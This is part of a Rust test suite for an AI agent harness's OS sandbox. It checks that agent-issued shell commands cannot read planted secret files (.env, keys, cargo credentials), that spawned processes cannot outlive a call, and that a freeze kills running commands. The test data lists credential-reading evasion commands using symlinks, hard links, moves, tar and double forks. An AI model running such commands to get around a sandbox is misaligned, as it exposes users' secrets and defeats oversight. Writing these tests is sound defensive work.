                "mkdir -p node_modules/p && echo x > node_modules/p/.mcp.json && echo OK".into()
            ])
            .collect::<Vec<_>>()
            .join("; ");
        let prompter = common::ScriptedPrompter::new();
        let f = fixture_in(dir, vec![call(json!({ "command": script })), done()], |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox.clone()))
                .prompter(prompter.clone())
                .mode(HarnessMode::Auto)
        })
        .await;
        let events = f.send("go").await;
        assert_eq!(prompter.count(), 0, "the command ran unapproved");
        let response = response_of(&events, "bash");
        let stdout = response["stdout"].as_str().unwrap();
        assert_eq!(stdout, "OK\n", "{:?}: {response}", attempts);
        if servers {
            assert_eq!(std::fs::read_to_string(f.path(".mcp.json")).unwrap(), config);
            assert_eq!(std::fs::read_to_string(f.path("tools/server.py")).unwrap(), "kept");
        } else {
            assert!(std::fs::symlink_metadata(f.path(".mcp.json")).is_err());
        }
    }
}

/// No sandboxed command, unapproved in Auto or read-only in Plan, reads a file `read_file`
/// refuses, by any name or after moving it; writing one and listing it still work, and so does
/// reading a template or what the workspace lets commands read.
#[tokio::test(flavor = "multi_thread")]
async fn sandboxed_commands_do_not_read_excluded_secret_files() {
    let Some(sandbox) = platform_sandbox() else { return };
    let attempts = [
        "cat .env",
        "cat sub/../.env",
        "cat nested/app/.env.production",
        "cat keys/server.key",
        "ln -s .env link.txt && cat link.txt",
        "ln .env hard.txt && cat hard.txt",
        "cp .env copy.txt && cat copy.txt",
        "mv .env moved.txt && cat moved.txt",
        "mv nested away; cat away/app/.env.production nested/app/.env.production",
        "cat config/live",
        "grep -r canary . --include='.env*' --include='*.key'",
        "tar cf - .env | cat",
        "while read -r line; do echo \"$line\"; done < .env",
    ];
    for mode in [HarnessMode::Auto, HarnessMode::Plan] {
        let dir = tempfile::tempdir().unwrap();
        for sub in ["sub", "nested/app", "keys", "config"] {
            std::fs::create_dir_all(dir.path().join(sub)).unwrap();
        }
        // No pattern redacts this value: only the sandbox keeps it from the output.
        for file in [".env", "nested/app/.env.production", "keys/server.key", "config/live"] {
            std::fs::write(dir.path().join(file), "colour is canary yellow\n").unwrap();
        }
        std::os::unix::fs::symlink("live", dir.path().join("config/.env")).unwrap();
        std::fs::write(dir.path().join(".env.example"), "template\n").unwrap();
        std::fs::write(dir.path().join(".env.test"), "allowed\n").unwrap();
        // bubblewrap runs commands unapproved only when every protected path exists.
        for name in SANDBOX_PROTECTED_PATHS {
            let path = dir.path().join(name);
            if name.contains('.') && !name.starts_with('.') || *name == ".envrc" {
                std::fs::write(path, "").unwrap();
            } else if *name == ".mcp.json" {
                std::fs::write(path, "{}").unwrap();
            } else {
                std::fs::create_dir(path).unwrap();
            }
        }
        let mut script: Vec<String> =
            attempts.iter().map(|attempt| format!("({attempt}) 2>/dev/null")).collect();
        script.push("ls -a | grep -c '^.env$'; cat .env.example .env.test".into());
        let workspace = adk_devtools::Workspace::new(dir.path())
            .allow_bash(true)
            .allow_bash_reads([".env.test".to_string()]);
        let prompter = common::ScriptedPrompter::new();
        let f = fixture_in(dir, vec![call(json!({ "command": script.join("; ") })), done()], |b| {
            b.workspace(workspace)
                .shell(ShellIsolation::OsSandbox(sandbox.clone()))
                .prompter(prompter.clone())
                .mode(mode)
        })
        .await;
        let events = f.send("go").await;
        assert_eq!(prompter.count(), 0, "{mode:?}: the command ran unapproved");
        let response = response_of(&events, "bash");
        let stdout = response["stdout"].as_str().unwrap();
        assert!(!stdout.contains("canary"), "{mode:?}: {response}");
        assert!(stdout.ends_with("1\ntemplate\nallowed\n"), "{mode:?}: {response}");
        assert_eq!(
            std::fs::read_to_string(f.path(".env")).unwrap(),
            "colour is canary yellow\n",
            "{mode:?}: the file is where it was"
        );
    }
}

/// The responses of `commands`, run one after another in the workspace `dir` in Auto mode.
async fn run_sandboxed(
    dir: tempfile::TempDir,
    sandbox: OsSandboxConfig,
    commands: &[&str],
) -> (common::Fixture, Vec<Value>) {
    let script = commands
        .iter()
        .map(|command| call(json!({ "command": command })))
        .chain(std::iter::once(done()))
        .collect();
    let f = fixture_in(dir, script, |b| {
        b.shell(ShellIsolation::OsSandbox(sandbox))
            .mode(HarnessMode::Auto)
            .confirmation_handler(Arc::new(ApproveAll))
    })
    .await;
    let responses = bash_responses(&f.send("go").await);
    assert_eq!(responses.len(), commands.len(), "{responses:?}");
    (f, responses)
}

/// A workspace whose `app` directory holds a secret file and an instruction file.
fn workspace_with_app() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join("app")).unwrap();
    for file in [".env", "AGENTS.md", "main.txt"] {
        std::fs::write(dir.path().join("app").join(file), "colour is canary yellow\n").unwrap();
    }
    dir
}

/// A directory the harness cannot list is covered whole and stays read-only, whatever
/// permissions a command left it with, and the rest of the workspace stays usable.
#[tokio::test(flavor = "multi_thread")]
async fn a_directory_that_cannot_be_listed_is_covered_for_sandboxed_commands() {
    use std::os::unix::fs::PermissionsExt;

    let Some(sandbox) = platform_sandbox() else { return };
    for bits in ["311", "644", "000"] {
        let first = format!("cat app/main.txt && chmod {bits} app");
        let commands = [
            first.as_str(),
            "chmod 755 app; cat app/.env; echo x > app/AGENTS.md; mv app away; cat away/.env; \
             echo fine > other.txt && cat other.txt",
        ];
        let (f, responses) = run_sandboxed(workspace_with_app(), sandbox.clone(), &commands).await;
        let mode = std::fs::metadata(f.path("app")).unwrap().permissions().mode();
        std::fs::set_permissions(f.path("app"), std::fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(responses[0]["stdout"], "colour is canary yellow\n", "{bits}: {responses:?}");
        assert_eq!(format!("{:03o}", mode & 0o777), bits, "{responses:?}");
        assert_eq!(responses[1]["stdout"], "fine\n", "{bits}: {responses:?}");
        for file in [".env", "AGENTS.md"] {
            assert_eq!(
                std::fs::read_to_string(f.path("app").join(file)).unwrap(),
                "colour is canary yellow\n",
                "{bits}: {file}"
            );
        }
    }
}

/// No command runs while the workspace root cannot be listed, and the refusal says how to go on.
#[tokio::test(flavor = "multi_thread")]
async fn no_sandboxed_command_runs_while_the_root_cannot_be_listed() {
    use std::os::unix::fs::PermissionsExt;

    let Some(sandbox) = platform_sandbox() else { return };
    let (f, responses) = run_sandboxed(
        workspace_with_app(),
        sandbox,
        &["chmod 311 . && echo done", "cat app/.env; echo ran > app/ran.txt"],
    )
    .await;
    std::fs::set_permissions(f.path("."), std::fs::Permissions::from_mode(0o755)).unwrap();
    // Seatbelt may refuse the first; then the root stays listable and the second runs guarded.
    let text = responses[1].to_string();
    assert!(!text.contains("canary"), "{responses:?}");
    if responses[0]["stdout"] == "done\n" {
        assert!(text.contains("cannot be listed") && text.contains("chmod u+rwx"), "{text}");
        assert!(!f.path("app/ran.txt").exists());
    }
}

/// A secret file stays where the harness finds it: no command moves the directories above it
/// below one that is not searched, and what a link named stays covered without the link.
#[tokio::test(flavor = "multi_thread")]
async fn a_secret_file_stays_covered_whatever_a_command_moves_or_removes() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = workspace_with_app();
    std::fs::create_dir_all(dir.path().join("services/api")).unwrap();
    std::fs::create_dir(dir.path().join("config")).unwrap();
    for file in ["services/api/.env", "config/live"] {
        std::fs::write(dir.path().join(file), "colour is canary yellow\n").unwrap();
    }
    std::os::unix::fs::symlink("config/live", dir.path().join(".env")).unwrap();
    // Seatbelt refuses the file by its name wherever it is.
    let stays = !guards_protected_names(&sandbox);
    let (f, responses) = run_sandboxed(
        dir,
        sandbox,
        &[
            "mv services node_modules; mkdir -p target && mv app target/app; rm -f .env; echo moved",
            "cat node_modules/api/.env target/app/.env app/.env services/api/.env config/live; \
             echo read",
        ],
    )
    .await;
    assert_eq!(responses[0]["stdout"], "moved\n", "{responses:?}");
    assert_eq!(responses[1]["stdout"], "read\n", "{responses:?}");
    for path in ["app/.env", "services/api/.env"] {
        assert!(f.path(path).exists() || !stays, "{path} moved: {responses:?}");
    }
}

/// Neither the size of a workspace nor how deep a secret file lies lets a command read it.
#[tokio::test(flavor = "multi_thread")]
async fn secret_files_of_a_large_workspace_stay_unreadable() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = workspace_with_app();
    for file in 0..20_100 {
        std::fs::File::create(dir.path().join(format!("{file}.o"))).unwrap();
    }
    let deep = "deep/b/c/d/e/f/g/h/i/j";
    std::fs::create_dir_all(dir.path().join(deep)).unwrap();
    std::fs::write(dir.path().join(deep).join(".env"), "colour is canary yellow\n").unwrap();
    let command = format!("cat app/.env {deep}/.env; ls | wc -l | tr -d ' '");
    let (_f, responses) = run_sandboxed(dir, sandbox, &[&command]).await;
    assert_eq!(responses[0]["stdout"], "20102\n", "{responses:?}");
}

/// A command still runs where there are more secret files than an enforcer covers one by one,
/// and reads none of them. Only a root that holds that many itself is refused, with the reason.
#[tokio::test(flavor = "multi_thread")]
async fn a_workspace_with_thousands_of_secret_files_runs_commands_that_read_none() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = workspace_with_app();
    std::fs::create_dir(dir.path().join("certs")).unwrap();
    for file in 0..3_100 {
        std::fs::write(dir.path().join(format!("certs/{file}.pem")), "canary\n").unwrap();
    }
    let command = "cat certs/*.pem certs/7.pem app/.env; cat app/main.txt; echo ran";
    let (_f, responses) = run_sandboxed(dir, sandbox.clone(), &[command]).await;
    assert_eq!(
        responses[0]["stdout"], "colour is canary yellow\nran\n",
        "only the ordinary file was read: {responses:?}"
    );

    let dir = workspace_with_app();
    for file in 0..1_300 {
        std::fs::write(dir.path().join(format!("{file}.pem")), "canary\n").unwrap();
    }
    let bubblewrap = !guards_protected_names(&sandbox);
    let (_f, responses) = run_sandboxed(dir, sandbox, &["cat 7.pem; echo ran"]).await;
    let text = responses[0].to_string();
    if bubblewrap {
        assert!(text.contains("sandbox_reads") && !text.contains("canary"), "{text}");
    } else {
        assert_eq!(responses[0]["stdout"], "ran\n", "{text}");
    }
}

/// A build that fails in a directory kept read-only whole says only that the file system is
/// read-only, so the result names the directory.
#[tokio::test(flavor = "multi_thread")]
async fn a_result_names_the_directories_kept_whole() {
    let Some(sandbox) = platform_sandbox() else { return };
    let bubblewrap = !guards_protected_names(&sandbox);
    let dir = workspace_with_app();
    let (_f, responses) = run_sandboxed(dir, sandbox.clone(), &["echo ran"]).await;
    assert_eq!(responses[0].get("sandbox"), None, "{responses:?}");

    let dir = workspace_with_app();
    for package in 0..1_500 {
        let package = dir.path().join(format!("packages/{package}"));
        std::fs::create_dir_all(&package).unwrap();
        std::fs::write(package.join("AGENTS.md"), "rules\n").unwrap();
    }
    let commands = ["echo x > app/out.txt && echo ran", "echo x > packages/7/out.txt"];
    let (_f, responses) = run_sandboxed(dir, sandbox, &commands).await;
    assert_eq!(responses[0]["stdout"], "ran\n", "{responses:?}");
    if bubblewrap {
        for response in &responses {
            let note = response["sandbox"]["note"].as_str().unwrap_or_default();
            assert!(note.contains("cannot write anywhere in them: packages."), "{response}");
        }
        assert_eq!(responses[1]["sandbox"]["denialSuspected"], true, "{responses:?}");
    } else {
        assert_eq!(responses[1]["exit_code"], 0, "{responses:?}");
    }
}

/// A link to a file in a directory that is excluded too leaves the workspace usable, and both
/// covered.
#[tokio::test(flavor = "multi_thread")]
async fn a_secret_link_into_an_excluded_directory_does_not_stop_commands() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join("secrets")).unwrap();
    std::fs::write(dir.path().join("secrets/dev.env"), "canary\n").unwrap();
    std::os::unix::fs::symlink("secrets/dev.env", dir.path().join(".env")).unwrap();
    let ws = adk_devtools::Workspace::new(dir.path())
        .allow_bash(true)
        .exclude_globs([".env".to_string(), "secrets".to_string()]);
    let command = "cat .env secrets/dev.env; ls secrets; echo ran";
    let f = fixture_in(dir, vec![call(json!({ "command": command })), done()], |b| {
        b.workspace(ws)
            .shell(ShellIsolation::OsSandbox(sandbox))
            .mode(HarnessMode::Auto)
            .confirmation_handler(Arc::new(ApproveAll))
    })
    .await;
    let responses = bash_responses(&f.send("go").await);
    assert_eq!(responses[0]["stdout"], "ran\n", "{responses:?}");
}

/// A sandboxed command reads the toolchains but not the home directory's credentials (H-1).
/// The check runs in a child of this test binary whose `HOME`, `CARGO_HOME` and `PATH` point
/// into a planted home: `credentials.toml`, another project's `.env` under a `PATH`
/// directory, and a dotenv file beside a program on `PATH` stay unreadable while the program,
/// the registry and the cargo configuration stay reachable.
#[tokio::test(flavor = "multi_thread")]
async fn sandboxed_commands_read_toolchains_but_not_the_secrets_of_the_home_directory() {
    const PLANTED_HOME: &str = "ADK_HARNESS_TEST_PLANTED_HOME";
    let Some(sandbox) = platform_sandbox() else { return };
    let Some(home) = std::env::var_os(PLANTED_HOME).map(PathBuf::from) else {
        use std::os::unix::fs::PermissionsExt;

        let dir = tempfile::tempdir().unwrap();
        let home = std::fs::canonicalize(dir.path()).unwrap();
        for (path, text, mode) in [
            (".cargo/credentials.toml", "token = \"PLANTED-CARGO-TOKEN\"\n", 0o600),
            (".cargo/config.toml", "[net]\nretry = 2\n", 0o644),
            (".cargo/registry/marker", "registry-ok\n", 0o644),
            ("Developer/other-project/.env", "PLANTED-PROJECT-ENV\n", 0o644),
            (".local/bin/hello-tool", "#!/bin/sh\necho tool-ran\n", 0o755),
            (".local/bin/.env", "PLANTED-BIN-ENV\n", 0o755),
        ] {
            let path = home.join(path);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, text).unwrap();
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(mode)).unwrap();
        }
        let path = std::env::join_paths(
            [home.join("Developer"), home.join(".local/bin")]
                .into_iter()
                .chain(["/usr/bin", "/bin", "/usr/sbin", "/sbin"].map(PathBuf::from)),
        )
        .unwrap();
        let test = concat!(
            module_path!(),
            "::sandboxed_commands_read_toolchains_but_not_the_secrets_of_the_home_directory"
        );
        let test = test.split_once("::").map_or(test, |(_, test)| test);
        let output = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", test, "--nocapture"])
            .env(PLANTED_HOME, &home)
            .env("HOME", &home)
            .env("CARGO_HOME", home.join(".cargo"))
            .env("PATH", path)
            .output()
            .unwrap();
        let report = format!(
            "{}{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        assert!(output.status.success() && report.contains("1 passed"), "{report}");
        return;
    };
    let script = format!(
        "for f in '{0}/.cargo/credentials.toml' '{0}/Developer/other-project/.env' \
           '{0}/.local/bin/.env'; do cat \"$f\" 2>/dev/null || echo denied; done; \
         hello-tool; cat '{0}/.cargo/registry/marker' && test -r '{0}/.cargo/config.toml' && \
         echo config-ok",
        home.display()
    );
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": script })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .mode(HarnessMode::Auto)
                .confirmation_handler(Arc::new(ApproveAll))
        },
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    let stdout = response["stdout"].as_str().unwrap();
    assert!(!stdout.contains("PLANTED"), "a planted secret was readable: {response}");
    assert_eq!(stdout.matches("denied").count(), 3, "{response}");
    for reached in ["tool-ran", "registry-ok", "config-ok"] {
        assert!(stdout.contains(reached), "{reached} missing: {response}");
    }
}

/// While a sandboxed command runs unapproved, a host file tool in another session waits for
/// it rather than reading the workspace mid-command (I26).
#[tokio::test(flavor = "multi_thread")]
async fn no_host_file_tool_runs_while_an_auto_allowed_command_does() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = tempfile::tempdir().unwrap();
    for path in SANDBOX_PROTECTED_PATHS {
        if [".git", ".adk", ".skills", ".claude", ".cargo"].contains(path) {
            std::fs::create_dir_all(dir.path().join(path)).unwrap();
        } else {
            std::fs::write(dir.path().join(path), "").unwrap();
        }
    }
    std::fs::write(dir.path().join("probe.txt"), "before\n").unwrap();
    let f = fixture_in(
        dir,
        vec![
            call(json!({ "command": "touch started && sleep 0.8 && echo after > probe.txt" })),
            ScriptedResponse::function_call("read_file", json!({ "path": "probe.txt" })),
            done(),
            done(),
        ],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .auto_allow_sandboxed()
                .prompter(common::ScriptedPrompter::new())
        },
    )
    .await;
    let other = f.harness.open_session(&f.user, Some(&common::session_id("s2"))).await.unwrap();
    let started = f.path("started");
    let command = common::collect(f.harness.send(&f.user, &f.session, "run it").await.unwrap());
    let read = async {
        while !started.exists() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        common::collect(f.harness.send(&f.user, &other, "read it").await.unwrap()).await
    };
    let (ran, read) = tokio::join!(command, read);
    assert_eq!(response_of(&ran, "bash")["exit_code"], 0, "{ran:#?}");
    let response = response_of(&read, "read_file");
    assert!(response.to_string().contains("after"), "read mid-command: {response}");
}

// ----- Process lifetime and governance (I20, I22, I23) -----

#[tokio::test(flavor = "multi_thread")]
async fn bash_runs_without_stdin_or_terminal_as_its_own_group_on_host_and_sandbox() {
    for sandboxed in [false, true] {
        // bubblewrap runs the command in its own PID namespace, where `$$` is not the host
        // PID; `--new-session` and `--die-with-parent` give it the same guarantees there.
        if sandboxed && !cfg!(target_os = "macos") {
            continue;
        }
        let sandbox = if sandboxed {
            let Some(sandbox) = platform_sandbox() else { continue };
            Some(sandbox)
        } else {
            None
        };
        let dir = tempfile::tempdir().unwrap();
        let f = fixture_in(
            dir,
            vec![
                call(json!({ "command": "echo $$ > pid.txt; cat; echo stdin-closed; sleep 2" })),
                done(),
            ],
            |b| {
                let b = b
                    .mode(HarnessMode::Auto)
                    .allow_host_shell_in_auto()
                    .confirmation_handler(Arc::new(ApproveAll));
                match sandbox {
                    Some(sandbox) => b.shell(ShellIsolation::OsSandbox(sandbox)),
                    None => b,
                }
            },
        )
        .await;
        let pid_file = f.path("pid.txt");
        let inspect = tokio::spawn(async move {
            for _ in 0..200 {
                if let Ok(pid) = std::fs::read_to_string(&pid_file) {
                    let pid = pid.trim().to_string();
                    let output = std::process::Command::new("ps")
                        .args(["-o", "pgid=,tty=", "-p", &pid])
                        .output()
                        .unwrap();
                    return (pid, String::from_utf8_lossy(&output.stdout).trim().to_string());
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("the command never started");
        });
        let events = f.send("go").await;
        let (pid, ps) = inspect.await.unwrap();
        let response = response_of(&events, "bash");
        assert!(response["stdout"].as_str().unwrap().contains("stdin-closed"), "{response}");
        let mut fields = ps.split_whitespace();
        assert_eq!(
            fields.next(),
            Some(pid.as_str()),
            "sandboxed={sandboxed}: not a group leader: {ps}"
        );
        let tty = fields.next().unwrap_or_default();
        assert!(tty == "??" || tty == "?", "sandboxed={sandboxed}: has a terminal: {ps}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn no_process_started_by_a_call_outlives_it_on_host_and_sandbox() {
    for (sandboxed, marker) in [(false, "31871"), (true, "31873")] {
        let sandbox = if sandboxed {
            let Some(sandbox) = platform_sandbox() else { continue };
            Some(sandbox)
        } else {
            None
        };
        let f = fixture_in(
            tempfile::tempdir().unwrap(),
            vec![call(json!({ "command": format!("(sleep {marker} &) ; sleep {marker}.5 & echo started") })), done()],
            |b| {
                let b = b.mode(HarnessMode::Auto).allow_host_shell_in_auto().confirmation_handler(Arc::new(ApproveAll));
                match sandbox {
                    Some(sandbox) => b.shell(ShellIsolation::OsSandbox(sandbox)),
                    None => b,
                }
            },
        )
        .await;
        let events = f.send("go").await;
        assert!(response_of(&events, "bash")["stdout"].as_str().unwrap().contains("started"));
        tokio::time::sleep(Duration::from_millis(300)).await;
        assert_eq!(
            processes_matching(&format!("sleep {marker}.5")),
            0,
            "sandboxed={sandboxed}: a background child survived"
        );
        // A double fork re-parents to init but stays in the group, so the group kill reaches it.
        assert_eq!(
            processes_matching(&format!("sleep {marker}$")),
            0,
            "sandboxed={sandboxed}: a double-forked child survived"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_freeze_kills_a_sandboxed_command_within_a_second() {
    let Some(sandbox) = platform_sandbox() else { return };
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": "sleep 31877; touch late.txt" })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .mode(HarnessMode::Auto)
                .confirmation_handler(Arc::new(ApproveAll))
        },
    )
    .await;
    let governance = f.harness.runner().governance().clone();
    let frozen_at = Arc::new(std::sync::Mutex::new(None));
    let stamp = frozen_at.clone();
    tokio::spawn(async move {
        while processes_matching("sleep 31877") == 0 {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        *stamp.lock().unwrap() = Some(Instant::now());
        governance.freeze("incident");
    });
    let stream = f.harness.send(&f.user, &f.session, "go").await.unwrap();
    let _ = tokio::time::timeout(
        Duration::from_secs(10),
        futures::StreamExt::collect::<Vec<_>>(stream),
    )
    .await
    .unwrap();
    let frozen_at = frozen_at.lock().unwrap().expect("the command started");
    let mut gone = None;
    for _ in 0..100 {
        if processes_matching("sleep 31877") == 0 {
            gone = Some(frozen_at.elapsed());
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let gone = gone.expect("the sandboxed command survived the freeze");
    assert!(gone < Duration::from_secs(1), "killed {gone:?} after the freeze");
    let end = f.records("harness.bash.end");
    assert_eq!(end[0].ext["killedByFreeze"], true);
    assert!(!f.path("late.txt").exists());
}

// ----- Secret files (I30) -----

#[tokio::test]
async fn grep_skips_env_files_by_default() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join(".env"), "OPENAI_API_KEY=CANARY-SECRET\n").unwrap();
    std::fs::write(dir.path().join("notes.txt"), "CANARY-SECRET is a placeholder\n").unwrap();
    let f = fixture_in(
        dir,
        vec![
            ScriptedResponse::function_call("grep", json!({ "pattern": "CANARY-SECRET" })),
            done(),
        ],
        |b| b,
    )
    .await;
    let events = f.send("go").await;
    let found = response_of(&events, "grep").to_string();
    assert!(found.contains("notes.txt"), "{found}");
    assert!(!found.contains(".env"), "grep read a secret file: {found}");
}

#[test]
fn the_launcher_policy_keeps_existing_protected_paths_read_only() {
    let dir = tempfile::tempdir().unwrap();
    let root = std::fs::canonicalize(dir.path()).unwrap();
    for sub in [".git/hooks", ".git/info"] {
        std::fs::create_dir_all(root.join(sub)).unwrap();
    }
    std::fs::write(root.join(".git/config"), "x").unwrap();
    std::fs::write(root.join("AGENTS.md"), "x").unwrap();
    let ws = adk_devtools::Workspace::new(&root).allow_bash(true);
    let launcher = SandboxLauncher::new(OsSandboxConfig {
        read_toolchains: false,
        ..with_enforcer(Arc::new(Passthrough))
    });
    let scratch = launcher.scratch_dir("app", "alice", "s1").unwrap();
    let mode = |policy: &SandboxPolicy, path: &std::path::Path| {
        policy
            .allowed_paths
            .iter()
            .filter(|entry| entry.path == path)
            .map(|entry| entry.mode)
            .collect::<Vec<_>>()
    };
    use adk_sandbox::sandbox::AccessMode::{ReadOnly, ReadWrite};
    let rw = launcher.policy(&ws, &scratch);
    assert_eq!(mode(&rw, &root), [ReadWrite]);
    for entry in [".git/hooks", ".git/config", ".git/info"] {
        assert_eq!(mode(&rw, &root.join(entry)), [ReadOnly], "{entry}");
    }
    assert!(mode(&rw, &root.join(".git")).is_empty(), "the index, refs and objects stay writable");
    assert_eq!(mode(&rw, &root.join("AGENTS.md")), [ReadOnly]);
    assert_eq!(mode(&rw, &scratch), [ReadWrite]);
    assert_eq!(rw.network, adk_sandbox::sandbox::NetworkAccess::Denied);
    assert_eq!(rw.env.get("HOME"), Some(&scratch.display().to_string()));
    let ro = launcher.read_only().policy(&ws, &scratch);
    assert_eq!(mode(&ro, &root), [ReadOnly]);
    assert_eq!(mode(&ro, &scratch), [ReadWrite]);
}

/// On a merged-`/usr` Linux host `/bin`, `/lib` and `/lib64` are symlinks into `/usr`; the
/// toolchain policy recreates them inside bubblewrap so `/bin/sh` and the dynamic loader
/// resolve. Skips where no enforcer runs (CI runners without `bwrap`).
#[tokio::test(flavor = "multi_thread")]
async fn a_shell_runs_under_the_toolchain_policy() {
    let Some(sandbox) = platform_sandbox() else { return };
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": "true && test -x /bin/sh && ls / > /dev/null && echo toolchain-ok" })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .mode(HarnessMode::Auto)
                .confirmation_handler(Arc::new(ApproveAll))
        },
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert_eq!(response["exit_code"], 0, "{response}");
    assert!(response["stdout"].as_str().unwrap().contains("toolchain-ok"), "{response}");
}
